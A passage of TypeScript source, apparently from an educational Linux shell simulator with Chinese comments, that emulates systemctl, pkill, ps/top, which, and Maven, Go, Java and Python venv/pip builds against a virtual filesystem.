    if (!isRoot) return result(state, [err("bash: kill: (1001) - Operation not permitted")], "nginx 是 root 的进程，得用 sudo", "permissions", "error");
    deployNginxStop(state);
    return result(state, [], "按名字停掉了 nginx", "processes", "pkill");
  }
  const hits = Object.values(state.deployApps || {}).filter((a) => a.status === "Running" && (full
    ? `${a.start} ${a.unit}`.toLowerCase().includes(hay)
    : deployProcessName(a).toLowerCase().includes(hay) || deployUnitKey(a.unit).toLowerCase().includes(hay)));
  // 孤儿进程（没有归属应用、只是占着端口）也按名字杀得掉
  const orphans = (state.listeners || []).filter((l) => l.process.toLowerCase().includes(hay) && !l.process.includes("nginx") && !hits.some((a) => a.pid === l.pid));
  if (!hits.length && !orphans.length) {
    return result(state, [err(`pkill: no process found matching "${pattern}"`)], "没有匹配的进程", "processes", "error");
  }
  for (const app of hits) deployStopApp(state, app, "SIGTERM");
  if (orphans.length) state.listeners = (state.listeners || []).filter((l) => !orphans.includes(l));
  return result(state, [], `按名字停掉了 ${hits.length + orphans.length} 个进程（pkill 成功时也是静默的）`, "processes", "pkill");
}

/* ─── systemctl（部署层版：多 reload / daemon-reload，且真的管单元文件） ── */

function deployUnitExists(state: ShellState, name: string): boolean {
  const node = getNode(state.linuxFs!, `/etc/systemd/system/${deployUnitKey(name)}.service`);
  return Boolean(node && node.type === "file");
}

/** daemon-reload：systemd 重新扫一遍单元文件目录（新写的 unit 才会被它看见） */
function deployDaemonReload(state: ShellState) {
  const root = state.linuxFs!;
  const dir = getNode(root, "/etc/systemd/system");
  const apps = deployAppMap(state);
  if (!dir?.children) return;
  for (const [name, node] of dir.children) {
    if (!name.endsWith(".service") || node.type !== "file" || !node.content) continue;
    const unit = parseDeployUnit(deployUnitKey(name), `/etc/systemd/system/${name}`, node.content);
    const key = unit.name;
    const existing = apps[key];
    const exec = unit.execArgs;
    const jar = exec.find((t) => t.endsWith(".jar"));
    const entry = exec.find((t) => /\.(mjs|js|py)$/.test(t) || t.startsWith("./") || t.startsWith("/usr/local/bin"));
    const dirOf = unit.workingDirectory || (jar ? dirname(resolvePath("/", jar, deployHomeOf(state))) : "/srv");
    apps[key] = {
      unit: key,
      dir: existing?.dir || dirOf,
      kind: existing?.kind || "systemd",
      start: unit.execStart || existing?.start || "",
      lang: existing?.lang || (jar ? "java" : exec.some((t) => /node|next|nuxt/.test(t)) ? "node" : exec.some((t) => /python|uvicorn/.test(t)) ? "python" : "go"),
      configFile: existing?.configFile,
      envFile: unit.environmentFile || existing?.envFile,
      env: existing?.env,
      health: existing?.health,
      healthBody: existing?.healthBody,
      routes: existing?.routes,
      port: existing?.port || resolveDeployPort(state, existing, unit),
      logFile: existing?.logFile || `/var/log/apps/${key}.log`,
      status: existing?.status === "Running" ? "Running" : "Stopped",
      pid: existing?.pid,
      loaded: true,
    };
    void entry;
  }
}

function deployStatusBlock(state: ShellState, name: string, unitFile: string | null): ShellLine[] {
  const app = findDeployApp(state, name);
  const key = deployUnitKey(name);
  if (!app && !unitFile) return [{ text: `Unit ${key}.service could not be found.`, tone: "alert" }];
  const desc = unitFile ? (parseDeployUnit(key, "", unitFile).description || `${key} service`) : `${key} service`;
  const enabled = deployUnitEnabled(state, key);
  const loadLine = unitFile
    ? `     Loaded: loaded (/etc/systemd/system/${key}.service; ${enabled ? "enabled" : "disabled"}; preset: enabled)`
    : "     Loaded: not-found (Reason: No such file or directory)";
  const activeLine = !unitFile
    ? "     Active: inactive (dead)"
    : app?.status === "Running"
      ? `     Active: active (running) since ${deployJournalStamp()}; 1min ago`
      : app?.status === "Failed"
        ? `     Active: failed (Result: exit-code) since ${deployJournalStamp()}; 2min ago`
        : "     Active: inactive (dead)";
  const lines: ShellLine[] = [
    { text: `● ${key}.service - ${desc}` },
    { text: loadLine },
    { text: activeLine },
  ];
  if (!unitFile) return lines;
  if (app?.status === "Running") {
    lines.push({ text: `   Main PID: ${app.pid} (${deployProcessName(app)})` });
    lines.push({ text: "      Tasks: 24 (limit: 9401)" });
    lines.push({ text: "     Memory: 312.4M" });
    lines.push({ text: "        CPU: 4.281s" });
    lines.push({ text: `     CGroup: /system.slice/${key}.service` });
    lines.push({ text: `             └─${app.pid} ${app.start}` });
  } else {
    lines.push({ text: `    Process: ${app?.pid || 2417} ExecStart=${app?.start || "?"} (code=exited, status=1/FAILURE)` });
    lines.push({ text: `   Main PID: ${app?.pid || 2417} (code=exited, status=1/FAILURE)` });
  }
  const entries = app ? deployJournalLines(state, app, 6, false) : [];
  if (entries.length) {
    lines.push({ text: "" });
    for (const l of entries) lines.push({ text: l, tone: /error|fail|exception|refused|required/i.test(l) ? "alert" : "normal" });
  }
  return lines;
}

function deployUserOf(state: ShellState): string {
  return state.currentUser || "deploy";
}

function deployUnitEnabled(state: ShellState, key: string): boolean {
  const wanted = getNode(state.linuxFs!, `/etc/systemd/system/multi-user.target.wants/${key}.service`);
  return Boolean(wanted);
}

function runSystemctl(state: ShellState, actual: string, isRoot: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const OP_LIST = ["start", "stop", "restart", "reload", "status", "enable", "disable", "is-enabled", "daemon-reload", "list-units", "list-unit-files", "cat", "mask", "unmask"];
  const op = args.find((a) => OP_LIST.includes(a)) || "status";
  const rawName = args.find((a) => !OP_LIST.includes(a) && !a.startsWith("-")) || "";
  const now = args.includes("--now");
  const key = deployUnitKey(rawName || "nginx");
  const unitFileNode = getNode(state.linuxFs!, `/etc/systemd/system/${key}.service`);
  const unitFile = unitFileNode && unitFileNode.type === "file" ? unitFileNode.content || "" : null;

  const needRoot = ["start", "stop", "restart", "reload", "enable", "disable", "daemon-reload", "mask", "unmask"].includes(op);
  if (needRoot && !isRoot) {
    if (op !== "daemon-reload" && !deployUnitExists(state, key) && key !== "nginx") {
      return result(state, [err(`Failed to ${op} ${key}.service: Unit ${key}.service not found.`)], `${key} 这个单元不存在`, "services", "error");
    }
    return result(state, [rootRequired("systemctl", `systemctl ${op} ${key}`)], "需要管理员权限（root 或 sudo）", "permissions", "error");
  }

  if (op === "daemon-reload") {
    deployDaemonReload(state);
    return result(state, [], "重新加载了 systemd 单元（新写的 unit 现在它认识了）", "services", "daemon-reload");
  }
  if (op === "list-units" || op === "list-unit-files") {
    const apps = Object.values(state.deployApps || {});
    const rows = apps.map((a) => `${a.loaded ? "" : "  "}${deployUnitKey(a.unit)}.service loaded ${a.status === "Running" ? "active  running" : a.status === "Failed" ? "failed  failed " : "inactive dead   "} ${a.start.slice(0, 40)}`);
    if (op === "list-unit-files") {
      return result(state, [{ text: ["UNIT FILE                  STATE    PRESET", ...apps.map((a) => `${deployUnitKey(a.unit)}.service${" ".repeat(Math.max(1, 27 - key.length))}${deployUnitEnabled(state, deployUnitKey(a.unit)) ? "enabled" : "disabled"}  enabled`)].join("\n") }], "看了单元文件表", "services", "systemctl");
    }
    return result(state, [{ text: ["UNIT LOAD ACTIVE SUB DESCRIPTION", ...rows].join("\n") }], "看了已加载的单元", "services", "systemctl");
  }
  if (op === "cat") {
    if (!unitFile) return result(state, [err(`No files found for ${key}.service.`)], "没有这个单元", "services", "error");
    return result(state, (unitFile || "").split("\n").map((t) => ({ text: t })), `看了 ${key}.service 的原文`, "services", "systemctl");
  }

  if (key === "nginx") {
    if (op === "status") {
      const running = state.services?.nginx === "Running";
      return result(state, [
        { text: "● nginx.service - A high performance web server and a reverse proxy server" },
        { text: `     Loaded: loaded (/lib/systemd/system/nginx.service; enabled; preset: enabled)` },
        { text: `     Active: ${running ? "active (running) since " + deployJournalStamp() + "; 12min ago" : "inactive (dead)"}` },
        ...(running ? [{ text: "   Main PID: 1001 (nginx)" }, { text: "      Tasks: 3 (limit: 9401)" }] : []),
      ], `看了 nginx 的状态：${running ? "在跑" : "没在跑"}`, "services", "service-status");
    }
    if (op === "start" || op === "restart") {
      if (state.services?.nginx === "Running" && op === "start") return result(state, [], "nginx 已经在跑（systemd 成功时静默）", "services", "service-start");
      if (op === "restart") deployNginxStop(state);
      const parse = parseNginxFiles(state);
      if (parse.errors.length) {
        state.services = { ...state.services, nginx: "Stopped" };
        deployLogError(state, `[emerg] ${parse.errors[0].split(": ").slice(1).join(": ")}`);
        return result(state, [
          err(`Job for nginx.service failed because the control process exited with error code.`),
          err(`See "systemctl status nginx.service" and "journalctl -xe" for details.`),
        ], "nginx 配置有错，systemd 起不来", "services", "error");
      }
      state.deploySites = deploySiteTable(parse);
      state.deployNginxTest = { ok: true, at: deployStamp() };
      const started = deployNginxStart(state);
      if (started.length) {
        return result(state, [...started, err("Job for nginx.service failed because the control process exited with error code.")], "nginx 起不来", "services", "error");
      }
      return result(state, [], "启动了 nginx 服务", "services", "service-start");
    }
    if (op === "reload") {
      if (state.services?.nginx !== "Running") return result(state, [err("Failed to reload nginx.service: Unit nginx.service is not active, cannot reload.")], "nginx 没在跑，reload 不了", "services", "error");
      const reload = deployNginxReload(state);
      if (!reload.ok) return result(state, [...reload.lines, err("Job for nginx.service failed because the control process exited with error code.")], "配置有错，reload 被拒（线上还在用旧配置）", "services", "error");
      applyNginxListeners(state);
      return result(state, [], "重载了 nginx（不中断连接）", "services", "service-reload");
    }
    if (op === "stop") {
      deployNginxStop(state);
      return result(state, [], "停掉了 nginx", "services", "service-stop");
    }
    if (op === "enable" || op === "disable") {
      const dir = "/etc/systemd/system/multi-user.target.wants";
      makeDirs(state.linuxFs!, dir, "root", "root", 0o755);
      if (op === "disable") {
        deleteNode(state.linuxFs!, `${dir}/nginx.service`);
        return result(state, [ok(`Removed "${dir}/nginx.service".`)], "取消了 nginx 开机自启", "services", "service-disable");
      }
      makeSymlink(state.linuxFs!, `${dir}/nginx.service`, "/lib/systemd/system/nginx.service", "root", "root");
      return result(state, [ok(`Created symlink ${dir}/nginx.service → /lib/systemd/system/nginx.service.`)], "设置了 nginx 开机自启", "services", "service-enable");
    }
    if (op === "is-enabled") {
      state.exitCode = deployUnitEnabled(state, "nginx") ? 0 : 1;
      return result(state, [{ text: deployUnitEnabled(state, "nginx") ? "enabled" : "disabled" }], "查了 nginx 是否开机自启", "services", "systemctl");
    }
  }

  // 应用单元
  if (op === "status") return result(state, deployStatusBlock(state, key, unitFile), `看了 ${key} 的状态`, "services", "service-status");

  if (op === "enable" || op === "disable") {
    if (!unitFile) return result(state, [err(`Failed to ${op} ${key}.service: Unit ${key}.service not found.`)], `${key} 的单元文件都还没有`, "services", "error");
    const dir = "/etc/systemd/system/multi-user.target.wants";
    if (op === "disable") {
      deleteNode(state.linuxFs!, `${dir}/${key}.service`);
      return result(state, [ok(`Removed "${dir}/${key}.service".`)], `取消了 ${key} 开机自启`, "services", "service-disable");
    }
    makeDirs(state.linuxFs!, dir, "root", "root", 0o755);
    makeSymlink(state.linuxFs!, `${dir}/${key}.service`, `/etc/systemd/system/${key}.service`, "root", "root");
    // enable --now 顺手把它起起来（真机就是这么用的）
    const app = findDeployApp(state, key);
    if (now && app) {
      const res = deployStartApp(state, app, readDeployUnit(state, key)?.unit || null);
      if (!res.ok) {
        return result(state, [
          ok(`Created symlink ${dir}/${key}.service → /etc/systemd/system/${key}.service.`),
          err(`Job for ${key}.service failed because the control process exited with error code.`),
          err(`See "systemctl status ${key}.service" and "journalctl -xe" for details.`),
        ], `${key} 自启设好了但没起来`, "services", "error");
      }
      return result(state, [ok(`Created symlink ${dir}/${key}.service → /etc/systemd/system/${key}.service.`)], `设置了 ${key} 开机自启并启动`, "services", "service-enable");
    }
    return result(state, [ok(`Created symlink ${dir}/${key}.service → /etc/systemd/system/${key}.service.`)], `设置了 ${key} 开机自启`, "services", "service-enable");
  }

  if (!deployUnitExists(state, key)) {
    return result(state, [err(`Failed to ${op} ${key}.service: Unit ${key}.service not found.`)], `${key} 这个单元 systemd 不认识（文件写了也要 daemon-reload）`, "services", "error");
  }
  const loaded = findDeployApp(state, key);
  if (!loaded?.loaded) {
    return result(state, [err(`Failed to ${op} ${key}.service: Unit ${key}.service not found.`)], `单元文件存在，但 systemd 还没重新加载（先 daemon-reload）`, "services", "error");
  }

  if (op === "start" || op === "restart") {
    if (op === "restart" && loaded.status === "Running") deployStopApp(state, loaded);
    const unit = readDeployUnit(state, key)?.unit || null;
    const res = deployStartApp(state, loaded, unit);
    if (!res.ok) {
      return result(state, [
        err(`Job for ${key}.service failed because the control process exited with error code.`),
        err(`See "systemctl status ${key}.service" and "journalctl -xe" for details.`),
      ], `${key} 起不来（去 journalctl 看为什么）`, "services", "error");
    }
    return result(state, [], `${op} 了 ${key}（systemd 成功时一个字都不打）`, "services", "service-start");
  }
  if (op === "stop") {
    if (loaded.status !== "Running") return result(state, [], `${key} 本来就没在跑`, "services", "service-stop");
    deployStopApp(state, loaded);
    return result(state, [], `停掉了 ${key}`, "services", "service-stop");
  }
  if (op === "reload") {
    return result(state, [err(`Failed to reload ${key}.service: Job type reload is not applicable for unit ${key}.service.`)], "Type=simple 的单元不支持 reload，要重启", "services", "error");
  }
  if (op === "is-enabled") {
    const enabled = deployUnitEnabled(state, key);
    state.exitCode = enabled ? 0 : 1;
    return result(state, [{ text: enabled ? "enabled" : "disabled" }], `查了 ${key} 是否开机自启`, "services", "systemctl");
  }
  return result(state, [err(`Unknown operation ${op}.`)], "systemctl 的操作没认出来", "terminal", "error");
}

/* ─── ps / top / hostname / which（把应用进程也摆进去） ────────── */

function deployProcessRows(state: ShellState) {
  const rows = getProcessList(state.services || {});
  const user = deployUserOf(state);
  for (const p of rows) if (p.pid === 789) { p.user = user; p.command = "-bash"; }
  for (const app of Object.values(state.deployApps || {})) {
    if (app.status !== "Running" || !app.pid) continue;
    rows.push({
      pid: app.pid,
      user: user,
      cpu: app.lang === "java" ? "1.3" : "0.2",
      mem: app.lang === "java" ? "8.1" : "1.4",
      vsz: app.lang === "java" ? "4213840" : "741204",
      rss: app.lang === "java" ? "662312" : "88224",
      tty: "?",
      stat: "Ssl",
      start: "03:14",
      time: "0:12",
      command: app.start,
    });
  }
  // 孤儿进程：端口上真有人在听，但它不归任何 unit 管 —— 「上周手工 nohup 起的那个」
  const known = new Set(rows.map((r) => r.pid));
  for (const l of state.listeners || []) {
    if (known.has(l.pid) || l.process === "nginx") continue;
    rows.push({
      pid: l.pid, user, cpu: "0.0", mem: "0.9", vsz: "1243896", rss: "18304",
      tty: "?", stat: "Sl", start: "Sep09", time: "0:04", command: l.process,
    });
  }
  return rows;
}

function runPsLike(state: ShellState, actual: string): CommandResult {
  const { cmd, args } = deployParse(state, actual);
  const byCpu = args.some((a) => /--sort=-?%?cpu/.test(a));
  const byMem = args.some((a) => /--sort=-?%?mem/.test(a));
  let procs = deployProcessRows(state);
  if (byCpu) procs = [...procs].sort((a, b) => Number(b.cpu) - Number(a.cpu));
  else if (byMem) procs = [...procs].sort((a, b) => Number(b.mem) - Number(a.mem));
  if (cmd === "top") {
    const fullCmd = args.includes("-c");
    return result(state, [
      { text: formatTopOutput(procs, state.services || {}, fullCmd) },
      { text: "q to quit · Shift+P sort by CPU · Shift+M sort by memory · -c shows the full command line", tone: "warn" },
    ], "打开了进程仪表盘", "processes", "top");
  }
  return result(state, [{ text: formatProcessTable(procs) }], "查看了当前进程和 PID", "processes", "ps");
}

function runWhich(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const names = args.filter((a) => !a.startsWith("-"));
  if (!names.length) return result(state, [err("which: missing argument")], "which 后面要跟命令名", "terminal", "error");
  const lines: ShellLine[] = [];
  let missed = false;
  for (const name of names) {
    const found = DEPLOY_BIN[name];
    if (found) lines.push({ text: found });
    else {
      missed = true;
      lines.push(err(`which: no ${name} in (${(state.env?.PATH || "/usr/bin:/bin")})`));
    }
  }
  return result(state, lines, "查了命令装在哪（which 找不到就是不在 PATH 里）", missed ? "terminal" : "system", missed ? "error" : "which");
}

/* ─── 构建：maven / go / java / python ────────────────────────── */

function deployReadText(state: ShellState, dir: string, rel: string): string | null {
  const node = getNode(state.linuxFs!, resolvePath(dir, rel, deployHomeOf(state)), deployHomeOf(state));
  if (!node || node.type !== "file" || !node.content) return null;
  return node.content;
}

function deployArtifact(state: ShellState, dir: string, rel: string, bytes: number, owner: string) {
  const root = state.linuxFs!;
  const path = resolvePath(dir, rel, deployHomeOf(state));
  // mvn clean 已经把 target/ 整个删了，jar 是构建过程重新做出来的 —— 父目录得跟着建，
  // 否则 makeFile 找不到爹会静默什么都不写，「BUILD SUCCESS 但产物不存在」就成灵异事件了
  makeDirs(root, dirname(path), owner, owner, 0o755);
  const node = makeFile(root, path, "PK\u0003\u0004", owner, owner, 0o644);
  if (node) { node.size = bytes; node.modified = new Date(); }
}

function deployRemoveTree(state: ShellState, dir: string, rel: string) {
  deleteNode(state.linuxFs!, resolvePath(dir, rel, deployHomeOf(state)));
}

function runMaven(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const quiet = args.includes("-q") || args.includes("--quiet");
  const skipTests = args.some((a) => /-DskipTests|-Dmaven\.test\.skip/.test(a));
  const fIdx = args.findIndex((a) => a === "-f" || a === "--file");
  const pomPath = fIdx >= 0 ? args[fIdx + 1] : null;
  const home = deployHomeOf(state);
  const baseDir = pomPath ? dirname(resolvePath(state.cwd, pomPath, home)) : state.cwd;
  const pomRaw = deployReadText(state, baseDir, "pom.xml");
  const lines: ShellLine[] = [];
  if (!pomRaw) {
    lines.push(err("[ERROR] The goal you specified requires a project to execute but there is no POM in this directory (" + baseDir + "). Please verify you invoked Maven from the correct directory. -> [Help 1]"));
    lines.push(err("[ERROR] "));
    lines.push(err("[ERROR] For more information about the errors and possible solutions, please read the following articles:"));
    lines.push(err("[ERROR] [Help 1] http://cwiki.apache.org/confluence/display/MAVEN/MissingProjectException"));
    return result(state, lines, "当前目录没有 pom.xml：mvn 要在项目根目录跑", "terminal", "error");
  }
  // 自己的坐标要跳过 <parent>：真机 Maven 认的是 <project> 下自己那一份，
  // 照着第一个 <artifactId> 读会读成 spring-boot-starter-parent
  const pomSelf = pomRaw.replace(/<parent>[\s\S]*?<\/parent>/, "");
  const artifactId = /<artifactId>\s*([^<\s]+)\s*<\/artifactId>/.exec(pomSelf)?.[1] || basename(baseDir);
  const version = /<version>\s*([^<\s]+)\s*<\/version>/.exec(pomSelf)?.[1] || "1.0.0";
  const finalName = /<finalName>\s*([^<\s]+)\s*<\/finalName>/.exec(pomSelf)?.[1] || `${artifactId}-${version}`;
  const hasClean = args.includes("clean");
  const owner = getLinuxUser(state).name;

  if (!quiet) {
    lines.push({ text: "[INFO] Scanning for projects..." });
    lines.push({ text: `[INFO] ` });
    lines.push({ text: `[INFO] --------------------< com.opslab:${artifactId} >---------------------` });
    lines.push({ text: `[INFO] Building ${artifactId} ${version}` });
    lines.push({ text: `[INFO]   from pom.xml` });
    lines.push({ text: `[INFO] --------------------------------[ jar ]---------------------------------` });
  }
  if (hasClean) {
    deployRemoveTree(state, baseDir, "target");
    if (!quiet) lines.push({ text: "[INFO] --- clean:3.3.2:clean (default-clean) @ " + artifactId + " ---" });
    if (!quiet) lines.push({ text: "[INFO] Deleting " + baseDir + "/target" });
  }
  if (!quiet) lines.push({ text: "[INFO] --- resources:3.3.1:resources (default-resources) @ " + artifactId + " ---" });
  if (!quiet) lines.push({ text: "[INFO] Copying 2 resources from src/main/resources to target/classes" });
  if (!quiet) lines.push({ text: "[INFO] --- compiler:3.13.0:compile (default-compile) @ " + artifactId + " ---" });
  if (!quiet) lines.push({ text: "[INFO] Compiling 18 source files with javac [debug release 17] to target/classes" });
  if (!skipTests) {
    if (!quiet) lines.push({ text: "[INFO] --- surefire:3.2.5:test (default-test) @ " + artifactId + " ---" });
    if (!quiet) lines.push({ text: "[INFO] Tests run: 12, Failures: 0, Errors: 0, Skipped: 0" });
  } else if (!quiet) {
    lines.push({ text: "[INFO] Tests are skipped." });
  }
  // 多模块（Spring Cloud 那种父 POM）：reactor 会把每个子模块都打一遍，
  // 产物在各自的 <module>/target/ 下 —— 少打一个模块，后面就有服务起不来；
  // 父 POM 自己是 packaging=pom，不打 jar
  const modules = [...pomRaw.matchAll(/<module>\s*([^<\s]+)\s*<\/module>/g)].map((m) => m[1]);
  if (modules.length) {
    const summary: string[] = [];
    for (const mod of modules) {
      const modPom = deployReadText(state, `${baseDir}/${mod}`, "pom.xml");
      const modSelf = (modPom || "").replace(/<parent>[\s\S]*?<\/parent>/, "");
      const modArt = (modPom && /<artifactId>\s*([^<\s]+)\s*<\/artifactId>/.exec(modSelf)?.[1]) || mod;
      const modVer = (modPom && /<version>\s*([^<\s]+)\s*<\/version>/.exec(modSelf)?.[1]) || version;
      const modName = (modPom && /<finalName>\s*([^<\s]+)\s*<\/finalName>/.exec(modSelf)?.[1]) || `${modArt}-${modVer}`;
      deployRemoveTree(state, `${baseDir}/${mod}`, "target");
      lines.push({ text: `[INFO] --------------------< com.opslab:${modArt} >--------------------` });
      lines.push({ text: `[INFO] Building ${modArt} ${modVer}` });
      lines.push({ text: `[INFO]   from ${mod}/pom.xml` });
      lines.push({ text: `[INFO] --- jar:3.4.1:jar (default-jar) @ ${modArt} ---` });
      lines.push({ text: `[INFO] Building jar: ${baseDir}/${mod}/target/${modName}.jar` });
      deployArtifact(state, `${baseDir}/${mod}`, `target/${modName}.jar`, 24000000 + modName.length * 137, owner);
      summary.push(`[INFO] ${mod.padEnd(52, ".")} SUCCESS [  ${(2 + mod.length / 9).toFixed(3)} s]`);
    }
    lines.push({ text: "[INFO] ------------------------------------------------------------------------" });
    lines.push({ text: `[INFO] Reactor Summary for ${artifactId} ${version}:` });
    lines.push({ text: "[INFO] " });
    for (const s of summary) lines.push({ text: s });
    lines.push({ text: "[INFO] ------------------------------------------------------------------------" });
  } else {
    lines.push({ text: "[INFO] --- jar:3.4.1:jar (default-jar) @ " + artifactId + " ---" });
    lines.push({ text: "[INFO] Building jar: " + baseDir + "/target/" + finalName + ".jar" });
    deployArtifact(state, baseDir, "target/" + finalName + ".jar", 28174328, owner);
  }
  lines.push(ok("[INFO] BUILD SUCCESS"));
  lines.push({ text: "[INFO] Total time:  6.482 s" });
  lines.push({ text: "[INFO] Finished at: " + deployStamp() + "+08:00" });
  return result(state, lines, `把 ${artifactId} 打成了 target/${finalName}.jar`, "build", "mvn-package");
}

function runGo(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  const sub = args[0] || "";
  const home = deployHomeOf(state);
  const goMod = deployReadText(state, state.cwd, "go.mod");
  if (!goMod && sub !== "version" && sub !== "env") {
    return result(state, [err("go: go.mod file not found in current directory or any parent directory; see 'go help modules'")], "当前目录没有 go.mod：要在 Go 项目根目录跑", "terminal", "error");
  }
  if (sub === "build") {
    const oIdx = args.findIndex((a) => a === "-o");
    const out = oIdx >= 0 ? args[oIdx + 1] : null;
    const pkgs = args.slice(1).filter((a) => !a.startsWith("-") && a !== out);
    const target = pkgs.find((a) => a.startsWith("./") || a === ".") || ".";
    const dirPath = resolvePath(state.cwd, target, home);
    const dirNode = getNode(state.linuxFs!, dirPath, home);
    if (!dirNode) {
      return result(state, [err(`no Go files in ${dirPath}`)], "这个包目录不存在", "terminal", "error");
    }
    const owner = getLinuxUser(state).name;
    if (out) {
      const outPath = resolvePath(state.cwd, out, home);
      makeDirs(state.linuxFs!, dirname(outPath), owner, owner, 0o755);
      const node = makeFile(state.linuxFs!, outPath, "\u007fELF", owner, owner, 0o755);
      if (node) { node.size = 12438936; node.modified = new Date(); }
      return result(state, [], `编译出静态二进制 ${out}（真机 go build 成功时一个字都不打）`, "build", "go-build");
    }
    const moduleName = /^module\s+(\S+)/m.exec(goMod || "")?.[1] || basename(state.cwd);
    const binName = basename(moduleName);
    const node = makeFile(state.linuxFs!, resolvePath(state.cwd, binName, home), "\u007fELF", owner, owner, 0o755);
    if (node) { node.size = 12438936; node.modified = new Date(); }
    return result(state, [], `编译出静态二进制 ./${binName}`, "build", "go-build");
  }
  if (sub === "mod") {
    return result(state, [], "整理好了依赖（go.sum 已更新，真机静默）", "build", "go-mod");
  }
  if (sub === "test") {
    return result(state, [
      { text: `?   ${(/^module\s+(\S+)/m.exec(goMod || "")?.[1] || "ops-api")}/cmd/api\t[no test files]` },
      ok(`ok  ${(/^module\s+(\S+)/m.exec(goMod || "")?.[1] || "ops-api")}/internal/api\t0.412s`),
    ], "跑了 Go 单元测试", "build", "go-test");
  }
  if (sub === "version") return result(state, [{ text: "go version go1.22.5 linux/amd64" }], "看了 go 版本", "system", "go-version");
  return result(state, [err(`go ${sub}: unknown command`), { text: "Run 'go help' for usage." }], "go 子命令没认出来", "terminal", "error");
}

function runJava(state: ShellState, actual: string): CommandResult {
  const { args } = deployParse(state, actual);
  if (args.includes("-version") || args.includes("--version")) {
    return result(state, [
      { text: 'openjdk version "17.0.11" 2024-04-16' },
      { text: "OpenJDK Runtime Environment (build 17.0.11+9-Ubuntu-0ubuntu122.04)" },
      { text: "OpenJDK 64-Bit Server VM (build 17.0.11+9-Ubuntu-0ubuntu122.04, mixed mode, sharing)" },
    ], "看了 Java 版本", "system", "java-version");
  }
  const jarIdx = args.findIndex((a) => a === "-jar");
  if (jarIdx >= 0) {
    const jar = args[jarIdx + 1] || "";
    const home = deployHomeOf(state);
    const abs = resolvePath(state.cwd, jar, home);
    const node = getNode(state.linuxFs!, abs, home);
    if (!node || node.type !== "file") {
      return result(state, [err(`Error: Unable to access jarfile ${jar}`)], "jar 不在：先 mvn package 打出产物", "build", "error");
    }
    const apps = deployAppMap(state);
    const unit = basename(jar).replace(/-\d[\d.]*\.jar$/, "").replace(/\.jar$/, "");
    const app: DeployApp = apps[unit] || {
      unit, dir: dirname(abs), kind: "systemd", start: `java -jar ${jar}`,
      lang: "java", configFile: "src/main/resources/application.yml", health: "/actuator/health",
      logFile: `/var/log/apps/${unit}.log`, status: "Stopped",
    };
    app.lang = "java";
    apps[unit] = app;
    const res = deployStartApp(state, app, null);
    return result(state, res.ok ? res.lines : res.lines.map((l) => ({ ...l, tone: "error" as const })), res.ok ? `起了 ${unit}（前台跑着，端口 ${res.port}）` : `${unit} 没起来`, res.ok ? "services" : "error", res.ok ? "app-start" : "error");
  }
  return result(state, [err("Usage: java [options] -jar <jarfile> [args...]")], "只支持 java -jar 这种起法（真机上跑服务也是这么起的）", "terminal", "error");
}

function runPython(state: ShellState, actual: string, background: boolean): CommandResult {
  const { args } = deployParse(state, actual);
  const home = deployHomeOf(state);
  const tool = args[0] || "";
  const owner = getLinuxUser(state).name;

  if (tool === "-m" && args[1] === "venv") {
    const dir = args[2] || ".venv";
    const base = resolvePath(state.cwd, dir, home);
    makeDirs(state.linuxFs!, `${base}/bin`, owner, owner, 0o755);
    makeDirs(state.linuxFs!, `${base}/lib/python3.11/site-packages`, owner, owner, 0o755);
    makeFile(state.linuxFs!, `${base}/pyvenv.cfg`, "home = /usr/bin\ninclude-system-site-packages = false\nversion = 3.11.9\n", owner, owner, 0o644);
    makeFile(state.linuxFs!, `${base}/bin/activate`, "# virtualenv activate (teaching stub)\n", owner, owner, 0o644);
    const py = makeFile(state.linuxFs!, `${base}/bin/python`, "\u007fELF", owner, owner, 0o755);
    if (py) py.size = 6854528;
    makeSymlink(state.linuxFs!, `${base}/bin/python3`, "python", owner, owner);
    // 真机 venv 里 pip 是现成的（带一堆 --system-site-packages 之类的开关），
    // 学生照着文档敲 `.venv/bin/pip install -r requirements.txt` 时它必须真的在那
    makeFile(state.linuxFs!, `${base}/bin/pip`, "#!/srv/.venv/bin/python\n# -*- coding: utf-8 -*-\nimport re\nimport sys\nfrom pip._internal.cli.main import main\n\nif __name__ == '__main__':\n    sys.argv[0] = re.sub(r'(-script\\.pyw?|\\.exe)?$', '', sys.argv[0])\n    sys.exit(main())\n", owner, owner, 0o755);
    makeSymlink(state.linuxFs!, `${base}/bin/pip3`, "pip", owner, owner);
    return result(state, [], `建好了虚拟环境 ${dir}（真机静默）`, "build", "venv");
  }
  if (tool === "install" || (tool === "-m" && args[1] === "pip")) {
    const isPipModule = tool === "-m";
    const pipArgs = isPipModule ? args.slice(2) : args.slice(1);
    const rIdx = pipArgs.findIndex((a) => a === "-r" || a === "--requirement");
    const req = rIdx >= 0 ? pipArgs[rIdx + 1] : null;
    const text = req ? deployReadText(state, state.cwd, req) : null;
    if (req && !text) {
      return result(state, [err(`ERROR: Could not open requirements file: [Errno 2] No such file or directory: '${req}'`)], "requirements.txt 不在", "terminal", "error");
    }
    const pkgs = (text || "").split("\n").map((l) => l.trim()).filter((l) => l && !l.startsWith("#")).map((l) => l.split(/[=<>]/)[0]);
    // 真机 pip 不装进虚拟环境就拒绝干活（PEP 668 之后系统 Python 也拦）——先把 venv 摆在前头
    const venvDir = resolvePath(state.cwd, ".venv", home);
    if (!getNode(state.linuxFs!, venvDir)) {
      return result(state, [err("ERROR: Could not find an activated virtualenv (required).")], "先建虚拟环境：python3 -m venv .venv", "build", "error");
    }
    const lines: ShellLine[] = [];
    for (const p of pkgs) lines.push({ text: `Collecting ${p}` });
    for (const p of pkgs) lines.push({ text: `  Downloading ${p}-py3-none-any.whl (68 kB)` });
    const sitePath = `${venvDir}/lib/python3.11/site-packages`;
    const site = getNode(state.linuxFs!, sitePath);
    for (const p of pkgs) if (site) {
      makeDirs(state.linuxFs!, `${sitePath}/${p}`, owner, owner, 0o755);
    }
    // 依赖里带命令行工具的（uvicorn），pip 会把可执行文件装进 venv/bin/：
    // unit 里写的 ExecStart=/srv/ops-chat/.venv/bin/uvicorn 就靠这一步真的出现
    const venvBin = `${venvDir}/bin`;
    const pipStub = "#!/srv/.venv/bin/python\n# -*- coding: utf-8 -*-\nimport re\nimport sys\nfrom pip._internal.cli.main import main\n\nif __name__ == '__main__':\n    sys.argv[0] = re.sub(r'(-script\\.pyw?|\\.exe)?$', '', sys.argv[0])\n    sys.exit(main())\n";
